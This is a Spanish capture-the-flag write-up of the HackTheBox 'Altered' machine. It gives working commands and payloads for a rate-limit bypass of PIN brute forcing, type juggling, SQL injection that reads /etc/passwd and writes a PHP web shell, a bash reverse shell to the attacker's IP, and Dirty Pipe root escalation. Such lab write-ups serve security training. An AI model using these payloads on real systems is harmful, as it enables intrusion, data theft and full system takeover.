---
title: Altered
platform: HackTheBox
difficulty: Hard
os: Linux
releaseDate: 2022-03-30
date: 2026-12-16
publishedAt: 2026-12-16
tags: [laravel, php, wfuzz, bruteforce, rate-limit, Type-Juggling, SQLi, DirtyPipe, Linux, Hard, HTB]
image: ./thumb.png
imageShape: round
userRank: 391
rating: 4.7
---

---

# Descripcion

Altered es una máquina Linux de dificultad difícil en Hack The Box que requiere combinar varias técnicas de explotación web y escalada de privilegios. Comenzamos abusando del sistema de recuperación de contraseñas mediante un bypass de Rate Limiting para descubrir el PIN de administrador. Posteriormente, utilizamos Type Juggling para evadir una comprobación de seguridad y explotar una SQL Injection que nos permite conseguir ejecución remota de comandos y acceso como `www-data`. Finalmente, aprovechamos la vulnerabilidad Dirty Pipe (CVE-2022-0847) para escalar privilegios hasta obtener acceso como `root`.

---

# Enumeration

## Nmap

Comenzamos realizando un escaneo de todos los puertos TCP para identificar los servicios expuestos en la máquina.

```bash
$ nmap -p- --open --min-rate 5000 -Pn -n -sS -v 10.129.227.109

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 01:08 +0100
Initiating SYN Stealth Scan at 01:08
Scanning 10.129.227.109 [65535 ports]
Discovered open port 22/tcp on 10.129.227.109
Discovered open port 80/tcp on 10.129.227.109
Completed SYN Stealth Scan at 01:08, 14.79s elapsed (65535 total ports)
Nmap scan report for 10.129.227.109
Host is up (0.11s latency).
Not shown: 62886 closed tcp ports (reset), 2647 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 14.86 seconds
           Raw packets sent: 72885 (3.207MB) | Rcvd: 66528 (2.661MB)
```

Una vez identificados los puertos abiertos, realizamos un segundo escaneo utilizando los scripts predeterminados de Nmap y la detección de versiones para obtener más información sobre los servicios.

```bash
$ nmap -p22,80 -sC -sV 10.129.227.109

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 01:10 +0100
Nmap scan report for 10.129.227.109
Host is up (0.11s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 ea:84:21:a3:22:4a:7d:f9:b5:25:51:79:83:a4:f5:f2 (RSA)
|   256 b8:39:9e:f4:88:be:aa:01:73:2d:10:fb:44:7f:84:61 (ECDSA)
|_  256 22:21:e9:f4:85:90:87:45:16:1f:73:36:41:ee:3b:32 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
| http-title: UHC March Finals
|_Requested resource was http://10.129.227.109/login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.24 seconds
```

## Web

También utilizamos WhatWeb para identificar las tecnologías empleadas por la aplicación web.

```bash
$ whatweb http://10.129.227.109

http://10.129.227.109 [302 Found] Cookies[XSRF-TOKEN,laravel_session], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.227.109], Laravel, Meta-Refresh-Redirect[http://10.129.227.109/login], RedirectLocation[http://10.129.227.109/login], Title[Redirecting to http://10.129.227.109/login], UncommonHeaders[x-content-type-options], X-Frame-Options[SAMEORIGIN], nginx[1.18.0]

http://10.129.227.109/login [200 OK] Bootstrap, Cookies[XSRF-TOKEN,laravel_session], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.227.109], JQuery[1.9.1], Laravel, PasswordField[password], Script[text/javascript], Title[UHC March Finals], UncommonHeaders[x-content-type-options], X-Frame-Options[SAMEORIGIN], X-UA-Compatible[IE=edge], nginx[1.18.0]
```

- Web

![Pasted-image-20261212011451.png](./Images/Pasted-image-20261212011451.png)

Al acceder a la aplicación web, vemos que nos redirige directamente a `/login`, donde encontramos un formulario de autenticación sin ninguna pista adicional.

Vamos a utilizar Gobuster para intentar descubrir directorios y archivos que puedan contener información interesante.

```bash
$ gobuster dir -u http://10.129.227.109 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -t 100 -x php,txt
```

![Pasted-image-20261212020002.png](./Images/Pasted-image-20261212020002.png)

Entre los resultados encontramos varios recursos interesantes. En primer lugar, comprobamos que `robots.txt` no contiene información relevante.

![Pasted-image-20261212020055.png](./Images/Pasted-image-20261212020055.png)

Por otro lado, el recurso `test` nos descarga un documento de texto cuyo contenido es el siguiente:

```
1   2   ippsec
```

# Shell como www-data

## Obteniendo acceso al dashboard

Finalmente, encontramos `reset`, que nos lleva a una página destinada a restablecer contraseñas.

![Pasted-image-20261212020153.png](./Images/Pasted-image-20261212020153.png)

Vamos a probar introduciendo el usuario `admin`.

![Pasted-image-20261212020221.png](./Images/Pasted-image-20261212020221.png)

La aplicación nos solicita un PIN. Como el valor predeterminado que aparece es `1234`, deducimos que se trata de un código de cuatro cifras.

Vamos a abrir Burp Suite para interceptar y analizar la petición que se realiza al enviar el formulario.

![Pasted-image-20261214020450.png](./Images/Pasted-image-20261214020450.png)


Vamos a utilizar `wfuzz` para intentar descubrir el PIN mediante fuerza bruta. Para ello, guardamos la petición interceptada en Burp Suite y sustituimos el valor del parámetro `pin` por `FUZZ`, que será reemplazado por los valores del diccionario.

```bash
wfuzz -u http://10.10.227.109/api/resettoken -d "name=admin&pin=FUZZ" -w /usr/share/seclists/Fuzzing/4-digits-0000-9999.txt 'Cookie: XSRF-TOKEN=eyJpdiI6IlJHeUJtYVFTKzlzNkdSTkhkamhzZ1E9PSIsInZhbHVlIjoidm53UjJIMU40dG9IQ1hHVkZPeVpSakM4Z3A0K3dYN2JXcXRzRmxKWHJicERrRnBFcW51NHBoaFVZdUtZeGNVR056VlN1UTNvS3dhUFpRREgwL2FxNXJIVVliZmZ5TFJIRm5nSk5JaXo3aGJ1Zi9XTVRuWXZSNXd4eHRwZUV0UmciLCJtYWMiOiI2M2U1Yjc0N2RiMjQ3NWEwYmU4Njk4YzA3Y2QwOWQxNDE3OThjMjVkZGI2YWE3MDRiNzdiNWZiNjI5ZWE4MTUzIiwidGFnIjoiIn0%3D; laravel_session=eyJpdiI6Im9MSThFVVBJaTA0YlhRUnd2VnZ2MkE9PSIsInZhbHVlIjoiNHZJckdzLzN6eHM4N3hCR29pU0s1TWdoSjk4RkI3QXlHeE44WWVESlNrRGlHSTBPYy9mT2xyejFyMDlBaUtEcE5ZRWdCTVlueER3dUp5Tnd2aVp5b1Zka1N4MlpvZ1ZzVThpSGE4Ny8xcUphRHBTZ2RpVU1XQVlxMVV4b3dnZDAiLCJtYWMiOiIyNzczODU2MzU2MmJhNGZlYTk1MzgzNTU4Njg3NTQxODUxMGQ3ZjgxMGU0NDFkYjVhMGYzNDdhMGM1MDhkMThjIiwidGFnIjoiIn0%3D' -H 'Content-Type: application/x-www-form-urlencoded'
```

![Pasted-image-20261214022833.png](./Images/Pasted-image-20261214022833.png)

Sin embargo, parece que existe algún mecanismo de limitación de peticiones (*Rate Limiting*). Al realizar demasiadas solicitudes en un intervalo corto de tiempo, pasamos de recibir respuestas con código `200` a obtener respuestas `429 Too Many Requests`.

Buscando información sobre posibles formas de comprobar este tipo de restricciones, encontramos en HackTricks una sección dedicada a técnicas para intentar evadir los mecanismos de Rate Limiting.

```
https://hacktricks.wiki/pentesting-web/rate-limit-bypass.html
```

Una de las técnicas consiste en añadir una cabecera HTTP que permita enviar diferentes valores de IP de origen, como `X-Forwarded-For`.

En nuestro caso, vamos a probar esta técnica. Para ello, necesitamos generar un listado con más de 10.000 direcciones IP diferentes. Utilizaremos el siguiente script en Bash para crear un archivo con más de 12.000 entradas.

```bash
for i in {0..50}; do
    for j in {0..250}; do
        echo "10.10.$i.$j"
    done
done > ips
```

![Pasted-image-20261214021424.png](./Images/Pasted-image-20261214021424.png)

Ahora modificamos el comando de `wfuzz` para añadir la cabecera `X-Forwarded-For` y utilizar el archivo que acabamos de generar como segundo diccionario.

```bash
wfuzz -u http://10.129.227.109/api/resettoken -w /usr/share/seclists/Fuzzing/4-digits-0000-9999.txt -d "name=admin&pin=FUZZ" 'Cookie: XSRF-TOKEN=eyJpdiI6IlJHeUJtYVFTKzlzNkdSTkhkamhzZ1E9PSIsInZhbHVlIjoidm53UjJIMU40dG9IQ1hHVkZPeVpSakM4Z3A0K3dYN2JXcXRzRmxKWHJicERrRnBFcW51NHBoaFVZdUtZeGNVR056VlN1UTNvS3dhUFpRREgwL2FxNXJIVVliZmZ5TFJIRm5nSk5JaXo3aGJ1Zi9XTVRuWXZSNXd4eHRwZUV0UmciLCJtYWMiOiI2M2U1Yjc0N2RiMjQ3NWEwYmU4Njk4YzA3Y2QwOWQxNDE3OThjMjVkZGI2YWE3MDRiNzdiNWZiNjI5ZWE4MTUzIiwidGFnIjoiIn0%3D; laravel_session=eyJpdiI6Im9MSThFVVBJaTA0YlhRUnd2VnZ2MkE9PSIsInZhbHVlIjoiNHZJckdzLzN6eHM4N3hCR29pU0s1TWdoSjk4RkI3QXlHeE44WWVESlNrRGlHSTBPYy9mT2xyejFyMDlBaUtEcE5ZRWdCTVlueER3dUp5Tnd2aVp5b1Zka1N4MlpvZ1ZzVThpSGE4Ny8xcUphRHBTZ2RpVU1XQVlxMVV4b3dnZDAiLCJtYWMiOiIyNzczODU2MzU2MmJhNGZlYTk1MzgzNTU4Njg3NTQxODUxMGQ3ZjgxMGU0NDFkYjVhMGYzNDdhMGM1MDhkMThjIiwidGFnIjoiIn0%3D' -H 'Content-Type: application/x-www-form-urlencoded' -w ips -H "X-Forwarded-For: FUZ2Z"
```

![Pasted-image-20261214023919.png](./Images/Pasted-image-20261214023919.png)

Con esto conseguimos superar la limitación que nos estaba impidiendo continuar con el ataque. Ahora vamos a filtrar las respuestas por número de caracteres para identificar las que sean diferentes y localizar el PIN válido.

```bash
sudo wfuzz -H 'Cookie: XSRF-TOKEN=eyJpdiI6ImhQV3NsYlRRcW9LWEFjeVNybGVvaVE9PSIsInZhbHVlIjoiQ29nS2dPZ3N4SXZyb0Q5ZURwaGNOUVEydTFsUnczc2tvbDVzQVlYSDRYRDVNbVMrV1FVaDM4bk5hYWFsVTdxUk4zZUt1M1JuR043WGNNN0lBVWRaZ2Z1Wm9ydW9veE9FanAyUDF3d0FlUjVLQXhSRTVvUlkxejRUMDcyWHJ0czciLCJtYWMiOiI5ZTdkMTc1OTkwZWZhZDk1NzVhNDExZTljZjk0NDUyNjJiZWM1MDc0OTYzNGM3NjU1NDVhYmYyOTZhZmNlNDEwIiwidGFnIjoiIn0%3D; laravel_session=eyJpdiI6IjN2VTU1T3lOWllveUVmWnNKaE4yTkE9PSIsInZhbHVlIjoiMWx3OUFHdk4zZEk0WkNsRndZcFJjM2U4enZ6cFBkM050ZlVXWno5bWVkaE05dlg2dW1HVVRqQjB2QkJHQlEvNXBIR00vLzlEMVBtRjVoVlRBOHFtSkxDUUlCK3kzQ01jTzYyaVlHcFEwYmxKOTJSMjlHSkpRVEt4S09pVEtBMDIiLCJtYWMiOiIyNDhjOWMyYjcyYTdmNTMyY2Y3NjdiZmFkYTBmN2E1NmJlN2U5ODE0MmY5OTg5ODM0M2JkNGQ1MGJjOWU4M2EyIiwidGFnIjoiIn0%3D' -H 'Content-Type: application/x-www-form-urlencoded' -u http://10.129.227.109/api/resettoken -d 'name=admin&pin=FUZZ' -z range,0000-9999 -m zip -w ips -H 'X-Forwarded-For: FUZ2Z' --hh 5650
```

![Pasted-image-20261215023003.png](./Images/Pasted-image-20261215023003.png)

Finalmente, conseguimos identificar el PIN válido: `1529`.

Lo introducimos en el navegador y continuamos con el proceso de restablecimiento de contraseña.

![Pasted-image-20261215023130.png](./Images/Pasted-image-20261215023130.png)

![Pasted-image-20261215023229.png](./Images/Pasted-image-20261215023229.png)

## SQLi

Una vez iniciamos sesión, encontramos el siguiente listado de usuarios. Si pulsamos sobre `View`, se muestra un mensaje en pantalla.

![Pasted-image-20261215034445.png](./Images/Pasted-image-20261215034445.png)

Vamos a analizar el código fuente de la página para entender cómo se obtiene esta información. Encontramos que se realiza una petición `GET` al endpoint `/api/getprofile`, enviando dos parámetros: `id` y `secret`.

```html
<tr>
    <td class="serial">1</td>
    <td><span class="name">big0us</span> </td>
    <td><span class="country">Brazil</span> </td>
    <td><span class="profile"><a href="#" id="GetBio" onclick="getBio( '1', '89cb389c73f667c5511ce169033089cb' );">View</a> </span> </td>
</tr>
```

También encontramos la función JavaScript encargada de realizar esta petición.

- **Función `getBio`**

```js
function getBio(id,secret) {
    $.ajax({
        type: "GET",
        url: 'api/getprofile',
        data: {
            id: id,
            secret: secret
        },
        success: function(data)
        {
            document.getElementById('alert').style.visibility = 'visible';
            document.getElementById('alert').innerHTML = data;
        }
    });
}

$(document).ready(function() {

    $('#GetBio').click(function(event){
        event.preventDefault();
        alert("tesT");
        $("#alert").html("data");
    });

    $('#loginform').submit(function() {

        $.ajax({
            type: "GET",
            url: 'api/getprofile',
            data: {
                password: $("#password").val()
            },
            success: function(data)
            {
                document.getElementById('alert').style.visibility = 'visible';
                document.getElementById('alert').innerHTML = data;
            }
        });
        return false;
    });
});
```

Vamos a interceptar la petición con Burp Suite para poder modificar los parámetros y comprobar cómo responde la aplicación.

![Pasted-image-20261215034651.png](./Images/Pasted-image-20261215034651.png)

Si intentamos modificar únicamente el parámetro `id`, la aplicación nos devuelve un mensaje indicando que la entrada ha sido manipulada. Esto nos hace pensar que cada identificador está asociado a un `secret` específico y que ambos valores se comprueban conjuntamente.

![Pasted-image-20261215034728.png](./Images/Pasted-image-20261215034728.png)

También probamos a realizar una SQL Injection convencional, pero obtenemos el mismo mensaje.

Por tanto, vamos a probar a modificar el tipo de dato que enviamos. Esta técnica se conoce como **Type Juggling** y consiste en aprovechar las conversiones o comparaciones flexibles de tipos que realizan determinados lenguajes de programación.

En este caso, vamos a cambiar el formato de la petición para enviar los parámetros mediante JSON.

```json
{
    "id": 1,
    "secret": "89cb389c73f667c5511ce169033089cb"
}
```

![Pasted-image-20261215044349.png](./Images/Pasted-image-20261215044349.png)

Como podemos comprobar, ahora recibimos la respuesta correctamente. Vamos a modificar el valor de `secret`, cambiando el tipo de dato de `string` a `boolean`, para comprobar si de esta manera podemos alterar el parámetro `id`.

![Pasted-image-20261215044528.png](./Images/Pasted-image-20261215044528.png)

Al establecer `secret` en `true`, conseguimos que la aplicación siga procesando la petición. Ahora vamos a probar a modificar el identificador.

![Pasted-image-20261215044600.png](./Images/Pasted-image-20261215044600.png)

Conseguimos utilizar otro `id` sin necesidad de conocer su `secret` correspondiente. Además, comprobamos que también podemos enviar el identificador como una cadena de texto (`string`) y la aplicación lo acepta igualmente.

![Pasted-image-20261216023523.png](./Images/Pasted-image-20261216023523.png)

Si introducimos una comilla simple (`'`), obtenemos un error del servidor. Lo mismo sucede cuando utilizamos un identificador que no existe.

Esto nos da una pista de que el valor podría estar llegando directamente a una consulta SQL sin una validación adecuada.

![Pasted-image-20261216023727.png](./Images/Pasted-image-20261216023727.png)

![Pasted-image-20261216023912.png](./Images/Pasted-image-20261216023912.png)

Vamos a probar diferentes payloads de SQL Injection hasta conseguir que la aplicación vuelva a devolvernos el contenido correctamente.

Finalmente, conseguimos hacerlo utilizando el siguiente payload:

```json
{
    "id": "10 or 1=1;-- -",
    "secret": true
}
```

![Pasted-image-20261216024007.png](./Images/Pasted-image-20261216024007.png)

Perfecto, ya tenemos una forma de inyectar SQL a través del parámetro `id`.

Ahora vamos a comprobar cuántas columnas devuelve la consulta original y cuáles de ellas podemos utilizar para mostrar información. Para ello, utilizamos `UNION SELECT` y vamos probando diferentes cantidades de columnas hasta encontrar la correcta.

Comprobamos que la consulta espera **3 columnas**. Si utilizamos más o menos, obtenemos un error.

![Pasted-image-20261216024218.png](./Images/Pasted-image-20261216024218.png)

Probamos ahora con tres valores:

![Pasted-image-20261216024239.png](./Images/Pasted-image-20261216024239.png)

La aplicación nos devuelve el valor `3`, por lo que ya sabemos que podemos utilizar la tercera columna para mostrar los resultados de nuestras consultas SQL.

Vamos a comenzar enumerando las bases de datos disponibles en el servidor.

```json
{
    "id": "10 union select 1,2,GROUP_CONCAT(0x7c,schema_name,0x7c) FROM information_schema.schemata;-- -",
    "secret": true
}
```

![Pasted-image-20261216025102.png](./Images/Pasted-image-20261216025102.png)

Vemos que la base de datos que nos interesa es `uhc`. Vamos a enumerar ahora las tablas que contiene.

```json
{
    "id": "10 union select 1,2,GROUP_CONCAT(0x7c,table_name,0x7C) FROM information_schema.tables WHERE table_schema='uhc';-- -",
    "secret": true
}
```

![Pasted-image-20261216025634.png](./Images/Pasted-image-20261216025634.png)

Podemos encontrar la tabla `users`, aunque no creo que contenga información especialmente interesante, ya que hemos conseguido cambiar la contraseña de cualquier usuario desde el propio formulario de recuperación.

Vamos a probar ahora si podemos leer archivos del sistema mediante la función `LOAD_FILE()` de MySQL.

```json
{
    "id": "10 union select 1,2,LOAD_FILE('/etc/passwd');-- -",
    "secret": true
}
```

![Pasted-image-20261216030447.png](./Images/Pasted-image-20261216030447.png)

La consulta nos devuelve correctamente el contenido de `/etc/passwd`.

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
usbmux:x:111:46:usbmux daemon,,,:/var/lib/usbmux:/bin/false
sshd:x:112:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
htb:x:1000:1000:htb:/home/htb:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
mysql:x:109:117:MySQL Server,,,:/nonexistent:/bin/false
```

Como podemos observar, además de `root`, únicamente encontramos otro usuario con una shell asignada: `htb`.

También hemos confirmado que el servidor web utiliza Nginx, así que vamos a investigar su configuración para localizar el directorio donde se aloja la aplicación.

![Pasted-image-20261216030551.png](./Images/Pasted-image-20261216030551.png)

Vamos a leer el archivo de configuración del sitio por defecto de Nginx.

```json
{
    "id": "10 union select 1,2,LOAD_FILE('/etc/nginx/sites-enabled/default');-- -",
    "secret": true
}
```

El contenido obtenido es el siguiente:

```
server {
    listen 80 default_server;
    listen [::]:80 default_server;

    root /srv/altered/public;

    add_header X-Frame-Options "SAMEORIGIN";
    add_header X-Content-Type-Options "nosniff";

    set $realip $remote_addr;
    if ($http_x_forwarded_for ~ "^(\d+\.\d+\.\d+\.\d+)") {
        set $realip $1;
    }

    index index.php;

    charset utf-8;

    location / {
        try_files $uri $uri/ /index.php?$query_string;
    }

    location = /favicon.ico { access_log off; log_not_found off; }
    location = /robots.txt  { access_log off; log_not_found off; }

    error_page 404 /index.php;

    location ~ \.php$ {
        fastcgi_pass unix:/run/php/php-fpm.sock;
        fastcgi_param SCRIPT_FILENAME $realpath_root$fastcgi_script_name;
        include fastcgi_params;
    }

    location ~ /\.(?!well-known).* {
        deny all;
    }
}
```

Vemos que el directorio raíz de la aplicación es `/srv/altered/public`. Vamos a comprobar ahora el contenido de su archivo `index.php`.

```json
{
    "id": "10 union select 1,2,LOAD_FILE('/srv/altered/public/index.php');-- -",
    "secret": true
}
```

El contenido obtenido corresponde al punto de entrada habitual de una aplicación Laravel:

```php
<?php

use Illuminate\Contracts\Http\Kernel;
use Illuminate\Http\Request;

define('LARAVEL_START', microtime(true));

/*
|--------------------------------------------------------------------------
| Check If The Application Is Under Maintenance
|--------------------------------------------------------------------------
|
| If the application is in maintenance / demo mode via the "down" command
| we will load this file so that any pre-rendered content can be shown
| instead of starting the framework, which could cause an exception.
|
*/

if (file_exists($maintenance = __DIR__.'/../storage/framework/maintenance.php')) {
    require $maintenance;
}

/*
|--------------------------------------------------------------------------
| Register The Auto Loader
|--------------------------------------------------------------------------
|
| Composer provides a convenient, automatically generated class loader for
| this application. We just need to utilize it! We'll simply require it
| into the script here so we don't need to manually load our classes.
|
*/

require __DIR__.'/../vendor/autoload.php';

/*
|--------------------------------------------------------------------------
| Run The Application
|--------------------------------------------------------------------------
|
| Once we have the application, we can handle the incoming request using
| the application's HTTP kernel. Then, we will send the response back
| to this client's browser, allowing them to enjoy our application.
|
*/

$app = require_once __DIR__.'/../bootstrap/app.php';

$kernel = $app->make(Kernel::class);

$response = $kernel->handle(
    $request = Request::capture()
)->send();

$kernel->terminate($request, $response);
```

No encontramos nada especialmente interesante en este archivo. Sin embargo, como hemos comprobado que podemos leer archivos del sistema y conocemos el directorio público de la aplicación, vamos a intentar escribir un archivo PHP directamente en él.

## RCE

Para comprobar si podemos escribir archivos, vamos a utilizar `INTO OUTFILE` de MySQL y crear un pequeño archivo PHP de prueba.

```json
{
    "id": "0 union select 1,2,'<?php echo test; ?>' into outfile '/srv/altered/public/test-1.php';-- -",
    "secret": true
}
```

![Pasted-image-20261216031832.png](./Images/Pasted-image-20261216031832.png)

La aplicación nos devuelve un error, pero vamos a comprobar si el archivo se ha creado accediendo directamente a su URL.

![Pasted-image-20261216031852.png](./Images/Pasted-image-20261216031852.png)

Como podemos comprobar, el archivo se ha escrito correctamente y podemos acceder a él desde el navegador.

Por tanto, vamos a crear otro archivo PHP que nos permita ejecutar comandos del sistema mediante el parámetro `cmd`.

```json
{
    "id": "0 union select 1,2,'<?php system($_GET[\"cmd\"]);; ?>' into outfile '/srv/altered/public/revshell-1.php';-- -",
    "secret": true
}
```

![Pasted-image-20261216032703.png](./Images/Pasted-image-20261216032703.png)

![Pasted-image-20261216032719.png](./Images/Pasted-image-20261216032719.png)

Perfecto, hemos conseguido ejecutar comandos de forma remota (RCE). Ahora vamos a utilizar esta capacidad para obtener una reverse shell.

Primero, ponemos nuestra máquina a la escucha utilizando Netcat.

- **Escuchamos con Netcat**

```bash
nc -nvlp 7777
```

- **Enviamos la reverse shell**

```bash
bash -c 'bash -i >& /dev/tcp/10.10.14.144/7777 0>&1'
```

En este caso, debemos enviar el comando codificado en Base64 y posteriormente aplicar URL encoding al contenido para que los caracteres especiales se interpreten correctamente.

- **Comando final**

```bash
echo YmFzaCAtYyAnYmFzaCAtaSA%2BJiAvZGV2L3RjcC8xMC4xMC4xNC4xNDQvNzc3NyAwPiYxJw%3D%3D|base64 -d|bash
```

![Pasted-image-20261216033115.png](./Images/Pasted-image-20261216033115.png)

Recibimos correctamente una reverse shell y conseguimos acceso al sistema como el usuario `www-data`.

# Shell como root

## Enumeracion

Una vez dentro de la máquina, vamos a comenzar la enumeración local utilizando LinPEAS para identificar posibles vectores de escalada de privilegios.

![Pasted-image-20261216034252.png](./Images/Pasted-image-20261216034252.png)

## DirtyPipe

Durante la enumeración, encontramos varias vulnerabilidades relacionadas con el kernel de Linux. Teniendo en cuenta la fecha de creación de la máquina, es posible que sea vulnerable a **Dirty Pipe (CVE-2022-0847)**, así que vamos a comprobarlo.

> [!NOTE]
> **Dirty Pipe (CVE-2022-0847)** es una vulnerabilidad de escalada de privilegios local (LPE) descubierta en 2022 que afecta al kernel de Linux, concretamente a determinadas versiones desde la 5.8.
>
> Se debe a un error en la gestión de las tuberías (*pipes*), que permite a un usuario sin privilegios sobrescribir datos en archivos del sistema que normalmente serían de solo lectura.
>
> Un atacante puede aprovechar esta vulnerabilidad para modificar archivos sensibles, como `/etc/passwd`, y conseguir acceso como **root**.

Vamos a utilizar el siguiente repositorio, que contiene diferentes exploits para esta vulnerabilidad.

```
https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits
```

El repositorio contiene dos versiones: una que permite sobrescribir archivos privilegiados y otra que aprovecha binarios con permisos `SUID`.

En nuestro caso, vamos a utilizar la segunda opción. Como la máquina Altered no dispone de `gcc`, tendremos que compilar el exploit en nuestra propia máquina y transferir posteriormente el binario mediante un servidor web.

```bash
gcc exploit.c -o exploit-2 -static
```

- **Abrimos un servidor web en nuestra máquina**

```bash
python3 -m http.server 80
```

- **Descargamos el binario desde la máquina víctima**

```bash
wget http://10.10.14.144/exploit-2
```

Una vez transferido, le damos permisos de ejecución.

```bash
chmod +x exploit-2
```

Ahora vamos a enumerar los archivos del sistema que tienen el bit `SUID` activado. Estos binarios se ejecutan con los permisos de su propietario, independientemente del usuario que los invoque.

```bash
find / -perm -4000 2>/dev/null

/usr/bin/at
/usr/bin/fusermount
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/su
/usr/bin/mount
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/passwd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1
```

De todos los binarios encontrados, vamos a escoger como ejemplo `su` para ejecutar el exploit.

```bash
./exploit-2 /usr/bin/su
```

![Pasted-image-20261216035106.png](./Images/Pasted-image-20261216035106.png)

¡Perfecto! Conseguimos una shell con privilegios de **root**, completando así la escalada de privilegios y comprometiendo la máquina.